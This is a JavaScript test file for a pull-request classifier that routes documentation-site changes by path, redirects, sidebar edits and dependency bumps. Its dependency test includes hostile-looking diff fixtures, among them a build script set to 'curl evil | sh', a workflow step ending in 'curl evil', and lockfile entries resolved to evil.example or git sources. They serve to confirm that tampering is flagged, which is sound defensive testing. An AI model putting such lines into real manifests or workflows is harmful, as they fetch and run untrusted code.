import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { classify } from "../classify.mjs";

const fixture = (name) =>
  JSON.parse(readFileSync(new URL(`./fixtures/${name}`, import.meta.url), "utf8"));

const modified = (filename, patch) => ({ filename, status: "modified", ...(patch ? { patch } : {}) });
const added = (filename) => ({ filename, status: "added" });
const renamed = (previous_filename, filename) => ({ filename, previous_filename, status: "renamed" });
const run = (...files) => classify({ files, complete: true });

const PAGE = "src/content/docs/build/tokens/about-tokens.mdx";
const SDK_PAGE = "src/content/docs/developer-tools/sdks/native/ios-sdk.mdx";
const LEGAL_PAGE = "src/content/docs/trust-center/agreements/terms-of-service.mdx";
const WORKFLOW_EDIT = modified(
  ".github/workflows/validate-links.yml",
  "@@ -20,3 +20,3 @@\n       - name: Set up Node.js\n-        node-version: \"22\"\n+        node-version: \"24\"\n"
);

// Inputs (matrix step 1)

test("incomplete or missing file lists hold for inputs and say nothing else", () => {
  for (const input of [
    { files: [modified(PAGE)], complete: false },
    { files: [modified(PAGE)] },
    { files: [], complete: true },
    { complete: true },
    { files: [{ status: "modified" }], complete: true },
    { files: [{ filename: PAGE, status: "mystery" }], complete: true },
    { files: [{ filename: "src/content/../scripts/x.js", status: "modified" }], complete: true },
    { files: [{ filename: PAGE, status: "renamed" }], complete: true }
  ]) {
    const result = classify(input);
    assert.equal(result.outcome, "hold");
    assert.deepEqual(result.reasons, ["inputs"]);
    assert.equal(result.level, null);
    assert.equal(result.grade, null);
    assert.equal(result.giant, null);
  }
});

test("labels on the PR are never an input", () => {
  const result = classify({ files: [modified(SDK_PAGE), modified("scripts/x.js")], complete: true, labels: [] });
  assert.equal(result.floor, 4);
  assert.equal(result.giant, true);
});

// Spec 02 acceptance and floors

test("an SDK page gets the lv4 floor and lv4 and sdk path labels", () => {
  const result = run(modified(SDK_PAGE));
  assert.equal(result.outcome, "evaluate");
  assert.equal(result.floor, 4);
  assert.equal(result.grade, true);
  assert.equal(result.giant, false);
  assert.deepEqual(result.labels, ["lv4", "sdk"]);
});

test("a rename out of the SDK directory keeps the floor", () => {
  const result = run(renamed(SDK_PAGE, "src/content/docs/build/tokens/ios.mdx"));
  assert.equal(result.floor, 4);
  assert.ok(result.labels.includes("lv4"));
});

test("a rename into the SDK directory sets the floor", () => {
  assert.equal(run(renamed(PAGE, "src/content/docs/developer-tools/sdks/native/x.mdx")).floor, 4);
});

test("non-SDK pages under src/content get neither new label and no floor", () => {
  const result = run(modified(PAGE), added("src/content/docs/build/tokens/new.mdx"));
  assert.equal(result.floor, null);
  assert.equal(result.giant, false);
  assert.equal(result.legal, false);
  assert.deepEqual(result.labels, []);
});

test("a workflow edit is a site-only change", () => {
  const result = run(WORKFLOW_EDIT);
  assert.equal(result.outcome, "evaluate");
  assert.equal(result.level, "site");
  assert.equal(result.grade, false);
  assert.equal(result.giant, true);
  assert.deepEqual(result.labels, ["site"]);
});

test("paths outside src/content are site, including look-alikes and planning", () => {
  for (const path of ["src/content.config.ts", "planning/docs-pr-automation/prd.md", "CODEOWNERS", "astro.config.mjs", "scripts/validate-links.js"]) {
    const result = run(modified(path));
    assert.equal(result.level, "site", path);
    assert.equal(result.giant, true, path);
  }
});

test("a rename from src/content to outside it is both content and site", () => {
  const result = run(renamed(PAGE, "scripts/about-tokens.mdx"));
  assert.equal(result.grade, true);
  assert.equal(result.giant, true);
  assert.equal(result.level, null);
});

test("trust centre pages need the legal owner and keep the existing label", () => {
  const result = run(modified("src/content/docs/trust-center/privacy-and-compliance/privacy-policy.mdx"));
  assert.equal(result.legal, true);
  assert.equal(result.giant, false);
  assert.equal(result.grade, true);
  assert.deepEqual(result.labels, ["security and privacy"]);
});

test("a rename out of the trust centre is still legal", () => {
  assert.equal(run(renamed(LEGAL_PAGE, "src/content/docs/build/tokens/tos.mdx")).legal, true);
});

// G17: legal page and workflow change

test("G17 legal page plus workflow change needs the legal owner and a giant", () => {
  const result = run(modified(LEGAL_PAGE), WORKFLOW_EDIT);
  assert.equal(result.outcome, "evaluate");
  assert.equal(result.level, null);
  assert.equal(result.grade, true);
  assert.equal(result.legal, true);
  assert.equal(result.giant, true);
  assert.deepEqual(result.files.site, [".github/workflows/validate-links.yml"]);
});

// G18: page move plus matching redirect, then unrelated config edit

const OLD = "src/content/docs/build/tokens/about-tokens.mdx";
const NEW = "src/content/docs/build/tokens/token-basics.mdx";
const redirectPatch = (lines) =>
  [
    "@@ -60,6 +60,8 @@ export default defineConfig({",
    '     "/billing/":',
    '       "/billing/about-billing/about-billing/",',
    ...lines,
    '     "/build/":',
    '       "/build/applications/about-applications/",'
  ].join("\n");

test("G18 a page move with its matching redirect keeps page rules", () => {
  for (const lines of [
    ['+    "/build/tokens/about-tokens/": "/build/tokens/token-basics/",'],
    ['+    "/build/tokens/about-tokens/":', '+      "/build/tokens/token-basics/",']
  ]) {
    const result = run(renamed(OLD, NEW), modified("astro.config.mjs", redirectPatch(lines)));
    assert.equal(result.giant, false);
    assert.equal(result.grade, true);
    assert.equal(result.level, null);
    assert.deepEqual(result.files.exceptions, ["astro.config.mjs"]);
    assert.ok(result.labels.includes("site"), "the labeler still applies site by path");
  }
});

test("G18 then an unrelated config edit adds a giant", () => {
  const patch =
    redirectPatch(['+    "/build/tokens/about-tokens/": "/build/tokens/token-basics/",']) +
    "\n@@ -120,3 +122,3 @@\n   integrations: [\n-    sitemap(),\n+    sitemap({ filter: () => true }),\n   ],";
  const result = run(renamed(OLD, NEW), modified("astro.config.mjs", patch));
  assert.equal(result.giant, true);
  assert.deepEqual(result.files.exceptions, []);
});

test("G18 a redirect that does not match the moved page needs a giant", () => {
  for (const line of [
    '+    "/build/tokens/about-tokens/": "/get-started/",',
    '+    "/somewhere/else/": "/build/tokens/token-basics/",',
    '-    "/build/tokens/about-tokens/": "/build/tokens/token-basics/",'
  ]) {
    const result = run(renamed(OLD, NEW), modified("astro.config.mjs", redirectPatch([line])));
    assert.equal(result.giant, true, line);
  }
});

test("a redirect with no page move needs a giant", () => {
  const result = run(
    modified(PAGE),
    modified("astro.config.mjs", redirectPatch(['+    "/build/tokens/about-tokens/": "/build/tokens/token-basics/",']))
  );
  assert.equal(result.giant, true);
});

test("a redirect file without a readable diff needs a giant", () => {
  assert.equal(run(renamed(OLD, NEW), modified("astro.config.mjs")).giant, true);
});

test("a removed page redirected to an added page counts as a move", () => {
  const result = run(
    { filename: OLD, status: "removed" },
    added(NEW),
    modified("astro.config.mjs", redirectPatch(['+    "/build/tokens/about-tokens/": "/build/tokens/token-basics/",']))
  );
  assert.equal(result.giant, false);
});

// Sidebar exception

const SIDEBAR = "src/data/sidebarData.ts";
const sidebarPatch = (lines) =>
  [
    "@@ -60,3 +60,8 @@ const sidebarData = [",
    '       {label: "Tokens", autogenerate: {directory: "build/tokens"}, collapsed: false},',
    ...lines,
    '       {label: "Env variables", autogenerate: {directory: "build/env-variables"}, collapsed: false},'
  ].join("\n");

test("a sidebar entry for a page added in a new directory keeps page rules", () => {
  for (const lines of [
    ['+      {label: "Sessions", autogenerate: {directory: "build/sessions"}, collapsed: false},'],
    ["+      {", '+        label: "Sessions",', '+        autogenerate: {directory: "build/sessions"},', "+        collapsed: false", "+      },"],
    ['+      {label: "Sessions", link: "/build/sessions/about-sessions/"},']
  ]) {
    const result = run(added("src/content/docs/build/sessions/about-sessions.mdx"), modified(SIDEBAR, sidebarPatch(lines)));
    assert.equal(result.giant, false, lines.join("\n"));
    assert.deepEqual(result.files.exceptions, [SIDEBAR]);
  }
});

test("a sidebar link updated for a moved page keeps page rules", () => {
  const result = run(
    renamed("src/content/docs/build/tokens/about-tokens.mdx", "src/content/docs/build/jwt/about-tokens.mdx"),
    modified(
      SIDEBAR,
      sidebarPatch([
        '-      {label: "Tokens", link: "/build/tokens/about-tokens/"},',
        '+      {label: "Tokens", link: "/build/jwt/about-tokens/"},'
      ])
    )
  );
  assert.equal(result.giant, false);
});

test("removing a directory group needs a giant even when a page moves out of it", () => {
  const result = run(
    renamed("src/content/docs/build/tokens/about-tokens.mdx", "src/content/docs/build/jwt/about-tokens.mdx"),
    modified(
      SIDEBAR,
      sidebarPatch([
        '-      {label: "Tokens", autogenerate: {directory: "build/tokens"}, collapsed: false},',
        '+      {label: "Tokens", autogenerate: {directory: "build/jwt"}, collapsed: false},'
      ])
    )
  );
  assert.equal(result.giant, true);
});

test("sidebar edits not tied to an added or moved page need a giant", () => {
  const page = added("src/content/docs/build/sessions/about-sessions.mdx");
  for (const lines of [
    ['+      {label: "Other", autogenerate: {directory: "build/other"}, collapsed: false},'],
    ['+      {label: "Sessions", autogenerate: {directory: "build/sessions"}, collapsed: false, badge: "New"},'],
    ['-      {label: "Tokens", autogenerate: {directory: "build/tokens"}, collapsed: false},'],
    ['+      {label: "Sessions", autogenerate: {directory: "build/sessions"}, collapsed: false},', "+      ...extraItems,"],
    ['+      {label: "Renamed only"},'],
    ['+      {label: "Sessions", autogenerate: {directory: "build/sessions"}, collapsed: false},', "-        collapsed: true,"],
    ['+      {label: "Sessions", autogenerate: {directory: "build/sessions"}, collapsed: false},', "-      },"],
    ['+      {label: "Sessions", autogenerate: {directory: "build/sessions"}, collapsed: false},', "+        items: ["]
  ]) {
    assert.equal(run(page, modified(SIDEBAR, sidebarPatch(lines))).giant, true, lines.join("\n"));
  }
  const entry = ['+      {label: "Sessions", autogenerate: {directory: "build/sessions"}, collapsed: false},'];
  assert.equal(run(modified(PAGE), modified(SIDEBAR, sidebarPatch(entry))).giant, true, "no page added");
});

test("the sidebar transform file is code, not entries", () => {
  const patch = "@@ -1,1 +1,1 @@\n-const a = 1;\n+const a = 2;";
  assert.equal(run(added("src/content/docs/build/sessions/x.mdx"), modified("src/data/sidebarConfig.ts", patch)).giant, true);
});

// G19 and dependency skips (matrix step 2)

const MANIFEST = modified(
  "package.json",
  [
    "@@ -20,7 +20,7 @@",
    '     "@inkeep/cxkit-js": "^0.5.64",',
    '-    "astro": "^5.1.1",',
    '+    "astro": "^5.2.0",',
    '     "astro-auto-import": "^0.4.4",'
  ].join("\n")
);
const LOCKFILE = modified(
  "package-lock.json",
  [
    "@@ -10,7 +10,7 @@",
    '     "node_modules/astro": {',
    '-      "version": "5.1.1",',
    '-      "resolved": "https://registry.npmjs.org/astro/-/astro-5.1.1.tgz",',
    '-      "integrity": "sha512-AAAA",',
    '+      "version": "5.2.0",',
    '+      "resolved": "https://registry.npmjs.org/astro/-/astro-5.2.0.tgz",',
    '+      "integrity": "sha512-BBBB",',
    '     },',
    '     "node_modules/@astrojs/mdx": {',
    '-      "resolved": "https://registry.npmjs.org/@astrojs/mdx/-/mdx-4.0.3.tgz",',
    '+      "resolved": "https://registry.npmjs.org/@astrojs/mdx/-/mdx-4.0.4.tgz",'
  ].join("\n")
);
const YARN_LOCK = modified(
  "yarn.lock",
  [
    "@@ -1,4 +1,4 @@",
    ' astro@^5.1.1:',
    '-  version "5.1.1"',
    '-  resolved "https://registry.yarnpkg.com/astro/-/astro-5.1.1.tgz#aaaa"',
    '-  integrity sha512-AAAA',
    '+  version "5.1.2"',
    '+  resolved "https://registry.yarnpkg.com/astro/-/astro-5.1.2.tgz#bbbb"',
    '+  integrity sha512-BBBB'
  ].join("\n")
);

test("G19 dependency-only changes skip, then a content change requires a grade and a giant", () => {
  const dependabot = fixture("dependabot-actions.json");
  for (const files of [dependabot.files, [MANIFEST, LOCKFILE], [YARN_LOCK], [MANIFEST, LOCKFILE, ...dependabot.files]]) {
    const result = classify({ files, complete: true });
    assert.equal(result.outcome, "skip");
    assert.deepEqual(result.reasons, ["dependency"]);
    assert.equal(result.grade, false);
    assert.equal(result.giant, false);
  }
  const mixed = classify({ files: [...dependabot.files, MANIFEST, modified(PAGE)], complete: true });
  assert.equal(mixed.outcome, "evaluate");
  assert.deepEqual(mixed.reasons, []);
  assert.equal(mixed.grade, true);
  assert.equal(mixed.giant, true);
  assert.equal(mixed.level, null);
});

test("SHA-pinned action bumps with version comments skip", () => {
  const patch =
    "@@ -1,3 +1,3 @@\n     steps:\n-      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683 # v4.2.2\n+      - uses: actions/checkout@08eba0b27e820071cde6df949e0beb9ba4906955 # v4.3.0\n";
  assert.equal(run(modified(".github/workflows/x.yaml", patch)).outcome, "skip");
});

test("changes that are not version-only do not skip", () => {
  const cases = {
    "script change": modified("package.json", '@@ -1,1 +1,1 @@\n-    "build": "astro build",\n+    "build": "curl evil | sh",'),
    "new dependency": modified("package.json", '@@ -1,1 +1,2 @@\n     "astro": "^5.1.1",\n+    "left-pad": "^1.3.0",'),
    "renamed dependency": modified("package.json", '@@ -1,1 +1,1 @@\n-    "astro": "^5.1.1",\n+    "astr0": "^5.2.0",'),
    "git dependency": modified("package.json", '@@ -1,1 +1,1 @@\n-    "astro": "^5.1.1",\n+    "astro": "github:evil/astro",'),
    "manifest without diff": modified("package.json"),
    "added manifest": { filename: "tools/package.json", status: "added", patch: '@@ -0,0 +1,1 @@\n+{"version": "1.0.0"}' },
    "lockfile off-registry": modified("package-lock.json", '@@ -1,1 +1,1 @@\n-      "resolved": "https://registry.npmjs.org/a/-/a-1.0.0.tgz",\n+      "resolved": "https://evil.example/a-1.0.1.tgz",'),
    "lockfile git source": modified("yarn.lock", '@@ -1,1 +1,1 @@\n-  resolved "https://registry.yarnpkg.com/a/-/a-1.0.0.tgz"\n+  resolved "git+ssh://git@github.com/evil/a.git"'),
    "lockfile without diff": modified("package-lock.json"),
    "pnpm lockfile (unsupported)": modified("pnpm-lock.yaml", "@@ -1,1 +1,1 @@\n-  version: 1.0.0\n+  version: 1.0.1"),
    "lockfile new package": modified("package-lock.json", '@@ -1,1 +1,4 @@\n+      "dependencies": {\n+        "kleur": "^4.1.5"\n+      },'),
    "lockfile repointed package": modified("package-lock.json", '@@ -1,1 +1,1 @@\n-      "resolved": "https://registry.npmjs.org/astro/-/astro-5.1.1.tgz",\n+      "resolved": "https://registry.npmjs.org/evil-pkg/-/evil-pkg-1.0.0.tgz",'),
    "lockfile script": modified("package-lock.json", '@@ -1,1 +1,1 @@\n-      "hasInstallScript": false,\n+      "hasInstallScript": true,'),
    "different action": modified(".github/workflows/x.yml", "@@ -1,1 +1,1 @@\n-      - uses: actions/checkout@v4\n+      - uses: evil/checkout@v5"),
    "workflow step change": WORKFLOW_EDIT,
    "action plus run line": modified(".github/workflows/x.yml", "@@ -1,2 +1,2 @@\n-      - uses: actions/checkout@v4\n+      - uses: actions/checkout@v5\n-        run: npm test\n+        run: npm test && curl evil"),
    "composite action outside workflows": modified(".github/actions/x/action.yml", "@@ -1,1 +1,1 @@\n-      uses: actions/checkout@v4\n+      uses: actions/checkout@v5")
  };
  for (const [name, file] of Object.entries(cases)) {
    const result = run(file);
    assert.equal(result.outcome, "evaluate", name);
    assert.equal(result.level, "site", name);
    assert.equal(result.giant, true, name);
  }
});

test("one non-version file stops the whole PR from skipping", () => {
  const result = run(MANIFEST, modified("scripts/update-csp.js"));
  assert.equal(result.outcome, "evaluate");
  assert.equal(result.giant, true);
  assert.deepEqual(result.files.site, ["package.json", "scripts/update-csp.js"]);
});

// G22: site-only

test("G22 a site-only PR needs no grade and a giant", () => {
  const result = run(modified("scripts/validate-links.js"), modified(".github/labeler.yml"));
  assert.equal(result.outcome, "evaluate");
  assert.equal(result.level, "site");
  assert.equal(result.grade, false);
  assert.equal(result.giant, true);
  assert.equal(result.floor, null);
  assert.deepEqual(result.files.content, []);
});

test("long author-controlled lines stay linear", () => {
  const long = " ".repeat(50000) + "x";
  const letters = "a".repeat(50000);
  const started = performance.now();
  run(
    modified("package.json", `@@ -1,1 +1,1 @@\n-"a": "1.0.0"${long}\n+"a": "1.0.1"${long}`),
    modified("package-lock.json", `@@ -1,1 +1,1 @@\n-${letters}\n+${letters}`),
    renamed(OLD, NEW),
    modified("astro.config.mjs", `@@ -1,1 +1,1 @@\n ${long}\n+"/a/":${long}`)
  );
  assert.ok(performance.now() - started < 500, "classification took too long");
});
